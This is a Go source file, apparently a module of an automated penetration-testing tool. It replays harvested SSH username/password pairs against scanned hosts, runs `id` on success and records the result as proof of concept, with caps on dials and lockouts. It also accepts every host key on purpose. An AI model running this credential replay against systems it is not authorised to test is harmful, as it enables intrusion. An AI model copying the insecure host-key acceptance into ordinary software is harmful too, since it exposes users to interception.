package core

import (
	"context"
	"errors"
	"fmt"
	"net"
	"strings"
	"sync"
	"time"

	"golang.org/x/crypto/ssh"
)

// sshCredentialReplayStatus values are the observable per-row outcomes.
const (
	sshStatusConfirmed = "confirmed"
	sshStatusFailed    = "failed"
	sshStatusTimeout   = "timeout"
)

// Caps bound the module's dial volume so a credential replay cannot hammer a
// host's sshd into account lockout or open an unbounded fan-out.
const (
	maxSSHCredentials     = 20
	maxSSHAuthFailPerHost = 5   // per host: stop guessing once lockout territory is reached
	maxSSHDials           = 100 // absolute dial ceiling for one run
	maxSSHConcurrency     = 5   // concurrent worker goroutines
	sshHandshakeTimeout   = 10 * time.Second
	sshSessionTimeout     = 15 * time.Second
	sshReplayCommand      = "id"
)

// SSHCredential is one username/password pair to replay.
type SSHCredential struct {
	Username string `json:"username"`
	Password string `json:"password"`
}

// SSHCredentialReplay replays supplied credential pairs against SSH endpoints
// (post-exploitation: the agent feeds targets from port-scanning results and
// credentials harvested elsewhere). It records a full PoC with the host-key
// fingerprint, username, and the captured `id` transcript on success.
type SSHCredentialReplay struct {
	BaseModule
	Targets     []string
	Credentials []SSHCredential

	Mu      sync.Mutex
	results []SSHReplayResult
}

// SSHReplayResult is one entry of the module's result payload.
type SSHReplayResult struct {
	Host     string `json:"host"`
	Username string `json:"username"`
	Status   string `json:"status"`
	Detail   string `json:"detail"`
}

// NewSSHCredentialReplay creates the module with the default caps.
func NewSSHCredentialReplay(targets []string, credentials []SSHCredential) *SSHCredentialReplay {
	return &SSHCredentialReplay{
		BaseModule: BaseModule{
			Client:     NewHTTPClient(sshHandshakeTimeout),
			MaxThreads: maxSSHConcurrency,
		},
		Targets:     targets,
		Credentials: credentials,
	}
}

// addRow appends a result row under the module lock.
func (m *SSHCredentialReplay) addRow(host, username, status, detail string) {
	m.Mu.Lock()
	defer m.Mu.Unlock()
	m.results = append(m.results, SSHReplayResult{Host: host, Username: username, Status: status, Detail: detail})
}

// Execute dials each target with each credential pair, bounded by the caps:
// at most maxSSHDials total dials, maxSSHConcurrency concurrent workers, and
// maxSSHAuthFailPerHost authentication failures per host before the host is
// skipped (lockout avoidance).
func (m *SSHCredentialReplay) Execute(ctx context.Context) ([]SSHReplayResult, error) {
	if len(m.Targets) == 0 {
		return nil, fmt.Errorf("ssh_credential_replay: no targets supplied in the payload")
	}
	if len(m.Credentials) == 0 {
		return nil, fmt.Errorf("ssh_credential_replay: no credentials supplied in the payload")
	}

	mu := &sync.Mutex{}
	failedAuths := map[string]int{} // host -> recorded auth failure count
	dials := 0

	// Deduplicate hosts first: duplicate list entries would run concurrent
	// attempt loops against one sshd and bypass the per-host failure cap.
	seenHost := make(map[string]bool, len(m.Targets))
	deduped := m.Targets[:0]
	for _, host := range m.Targets {
		if seenHost[host] {
			continue
		}
		seenHost[host] = true
		deduped = append(deduped, host)
	}
	m.Targets = deduped

	// Attempts against one host run sequentially so the per-host failure cap
	// is observed before each dial (a cap checked only at submission would
	// race the in-flight dials it is meant to bound). Cross-host concurrency
	// stays at maxSSHConcurrency via the shared semaphore.
	sem := make(chan struct{}, maxSSHConcurrency)
	var wg sync.WaitGroup
hostLoop:
	for _, host := range m.Targets {
		if err := ctx.Err(); err != nil {
			break hostLoop
		}
		wg.Add(1)
		go func(host string) {
			defer wg.Done()
			for _, cred := range m.Credentials {
				if err := ctx.Err(); err != nil {
					return
				}
				mu.Lock()
				skip := failedAuths[host] >= maxSSHAuthFailPerHost
				mu.Unlock()
				if skip {
					m.addRow(host, cred.Username, sshStatusFailed, "skipped: per-host auth-failure cap reached (lockout avoidance)")
					continue
				}
				mu.Lock()
				if dials >= maxSSHDials {
					mu.Unlock()
					return
				}
				dials++
				mu.Unlock()
				select {
				case sem <- struct{}{}:
				case <-ctx.Done():
					return
				}
				res := m.dialHost(ctx, host, cred)
				<-sem
				if res.authFailure {
					mu.Lock()
					failedAuths[host]++
					mu.Unlock()
				}
				m.addRow(host, res.username, res.status, res.detail)
			}
		}(host)
	}
	wg.Wait()
	return m.results, nil
}

// dialOutcome carries one dial attempt's verdict plus whether the failure was
// an authentication failure (which counts toward the per-host lockout cap).
type dialOutcome struct {
	username, status, detail string
	authFailure              bool
}

// fingerprintRecorder captures the server's public-key fingerprint while
// accepting every host key. This is deliberate: the module replays
// already-harvested credentials as an authenticated post-exploitation step
// and trusts its operator's target list, not the network path. Storing the
// fingerprint (rather than silently ignoring the key) keeps the evidence
// chain auditable — a later operator can see exactly which host key served
// the session — without turning the replay tool into a MITM detector.
func fingerprintRecorder(fingerprint *string) ssh.HostKeyCallback {
	return func(hostname string, remote net.Addr, key ssh.PublicKey) error {
		*fingerprint = ssh.FingerprintSHA256(key)
		return nil
	}
}

// dialHost performs one credential attempt against one host:port with a 10s
// handshake timeout and a ctx-aware dial. On success it opens one session,
// runs `id`, and records a full PoC with the transcript.
func (m *SSHCredentialReplay) dialHost(ctx context.Context, hostPort string, cred SSHCredential) dialOutcome {
	out := dialOutcome{username: cred.Username, status: sshStatusFailed}

	// Dial TCP explicitly so both the dial and the SSH handshake are bounded
	// by the same timeout and cancellable by ctx.
	dialer := &net.Dialer{Timeout: sshHandshakeTimeout}
	rawConn, err := dialer.DialContext(ctx, "tcp", hostPort)
	if err != nil {
		if isTimeoutish(err) || ctx.Err() != nil {
			out.status = sshStatusTimeout
			out.detail = fmt.Sprintf("dial timed out or was cancelled: %v", firstErr(err, ctx.Err()))
		} else {
			out.detail = fmt.Sprintf("dial failed: %v", err)
		}
		return out
	}

	var fingerprint string
	config := &ssh.ClientConfig{
		User: cred.Username,
		Auth: []ssh.AuthMethod{ssh.Password(cred.Password)},
		// Record the server's key fingerprint and accept it. This is a
		// deliberate insecure-accept: the tool is an authenticated replay of
		// credentials the operator already holds, and refusing unknown keys
		// would make every first-contact replay fail. The fingerprint is kept
		// in the PoC row so the exact host key is auditable afterwards.
		HostKeyCallback: fingerprintRecorder(&fingerprint),
		Timeout:         sshHandshakeTimeout,
	}

	conn, chans, reqs, err := ssh.NewClientConn(rawConn, hostPort, config)
	if err != nil {
		rawConn.Close()
		if isAuthFailure(err) {
			out.authFailure = true
			out.detail = fmt.Sprintf("authentication rejected: %v", err)
		} else if isTimeoutish(err) || ctx.Err() != nil {
			out.status = sshStatusTimeout
			out.detail = fmt.Sprintf("handshake timed out or was cancelled: %v", firstErr(err, ctx.Err()))
		} else {
			out.detail = fmt.Sprintf("handshake failed: %v", err)
		}
		return out
	}
	client := ssh.NewClient(conn, chans, reqs)
	defer client.Close()

	// `id` is the cheap, near-universal identity command: it proves the
	// session executed and names the effective uid, which is exactly what a
	// replay needs to demonstrate.
	session, err := client.NewSession()
	if err != nil {
		out.detail = fmt.Sprintf("session open failed: %v", err)
		return out
	}
	defer session.Close()

	sessDone := make(chan error, 1)
	var output []byte
	go func() {
		outBytes, runErr := session.CombinedOutput(sshReplayCommand)
		output = outBytes
		sessDone <- runErr
	}()

	select {
	case runErr := <-sessDone:
		if runErr != nil {
			out.detail = fmt.Sprintf("command %q failed: %v", sshReplayCommand, runErr)
			return out
		}
		transcript := strings.TrimRight(string(output), "\n")
		out.status = sshStatusConfirmed
		out.detail = fmt.Sprintf("authenticated as %s, host key %s; %q output: %s", cred.Username, fingerprint, sshReplayCommand, transcript)
		// One full PoC per confirmed replay: description, the request
		// transcript (credential line + fingerprint), and the captured
		// command output. StatusCode 0 marks non-HTTP provenance.
		request := fmt.Sprintf("ssh %s@%s (password auth)\nhost key fingerprint: %s", cred.Username, hostPort, fingerprint)
		m.RecordFullPoC(out.detail, request, transcript, 0)
		return out
	case <-time.After(sshSessionTimeout):
		_ = session.Signal(ssh.SIGKILL)
		out.status = sshStatusTimeout
		out.detail = fmt.Sprintf("command %q did not return within %s", sshReplayCommand, sshSessionTimeout)
		return out
	case <-ctx.Done():
		out.status = sshStatusTimeout
		out.detail = fmt.Sprintf("command %q cancelled: %v", sshReplayCommand, ctx.Err())
		return out
	}
}

// isAuthFailure reports whether an ssh handshake error was specifically an
// authentication rejection (as opposed to a network or protocol failure).
func isAuthFailure(err error) bool {
	return err != nil && strings.Contains(err.Error(), "unable to authenticate")
}

// isTimeoutish reports whether err looks like a timeout/deadline/net
// cancellation rather than a clean refusal.
func isTimeoutish(err error) bool {
	if err == nil {
		return false
	}
	if errors.Is(err, context.DeadlineExceeded) || errors.Is(err, context.Canceled) {
		return true
	}
	var nerr net.Error
	if errors.As(err, &nerr) && nerr.Timeout() {
		return true
	}
	msg := strings.ToLower(err.Error())
	return strings.Contains(msg, "i/o timeout") ||
		strings.Contains(msg, "deadline exceeded") ||
		strings.Contains(msg, "connection timed out")
}

// firstErr prefers the primary error and falls back to the secondary one.
func firstErr(primary, fallback error) error {
	if primary != nil {
		return primary
	}
	return fallback
}

func init() {
	RegisterModule("ssh_credential_replay", func(payload map[string]any, onLog func(string)) (ExecutableModule, error) {
		targets := parseSSHTargets(payload)
		credentials := parseSSHCredentials(payload)
		if len(targets) == 0 {
			return nil, fmt.Errorf("ssh_credential_replay: at least one target (host[:port]) is required")
		}
		if len(credentials) == 0 {
			return nil, fmt.Errorf("ssh_credential_replay: at least one credential pair is required")
		}
		// Caps are enforced at construction so a payload cannot exceed them.
		if len(credentials) > maxSSHCredentials {
			credentials = credentials[:maxSSHCredentials]
		}

		onLog(fmt.Sprintf("Starting ssh_credential_replay against %d target(s) with %d credential set(s) (max %d dials, %d concurrent, %d auth failures per host)", len(targets), len(credentials), maxSSHDials, maxSSHConcurrency, maxSSHAuthFailPerHost))

		module := NewSSHCredentialReplay(targets, credentials)

		return ModuleWrapper{
			Module: module,
			ExecuteFunc: func(ctx context.Context) (any, error) {
				return module.Execute(ctx)
			},
		}, nil
	})
}

// parseSSHTargets accepts []any of strings, []string, or one comma-separated
// string; empty entries are dropped and a bare host defaults to port 22.
func parseSSHTargets(payload map[string]any) []string {
	var targets []string
	appendTarget := func(s string) {
		if s = strings.TrimSpace(s); s == "" {
			return
		}
		if !hostHasPort(s) {
			s = s + ":22"
		}
		targets = append(targets, s)
	}
	switch t := payload["targets"].(type) {
	case string:
		for _, part := range strings.Split(t, ",") {
			appendTarget(part)
		}
	case []any:
		for _, item := range t {
			switch v := item.(type) {
			case string:
				appendTarget(v)
			case map[string]any:
				// A single {"host": "...", "port": ...} map is also accepted.
				if host := PayloadString(v, "host", ""); host != "" {
					if port := PayloadString(v, "port", ""); port != "" {
						appendTarget(host + ":" + port)
					} else {
						appendTarget(host)
					}
				}
			}
		}
	case []string:
		for _, item := range t {
			appendTarget(item)
		}
	}
	return targets
}

// parseSSHCredentials mirrors cross_target_credential_testing's list-of-maps
// payload shape ({"username","password"} pairs) and falls back to the single
// payload-level username/password injected by the session plumbing.
func parseSSHCredentials(payload map[string]any) []SSHCredential {
	var credentials []SSHCredential
	if credsAny, ok := payload["credentials"].([]any); ok {
		for _, item := range credsAny {
			if m, ok := item.(map[string]any); ok {
				username := PayloadString(m, "username", "")
				password := PayloadString(m, "password", "")
				if username != "" {
					credentials = append(credentials, SSHCredential{Username: username, Password: password})
				}
			}
		}
	}
	if len(credentials) == 0 {
		username := PayloadString(payload, "username", "")
		password := PayloadString(payload, "password", "")
		if username != "" {
			credentials = append(credentials, SSHCredential{Username: username, Password: password})
		}
	}
	return credentials
}
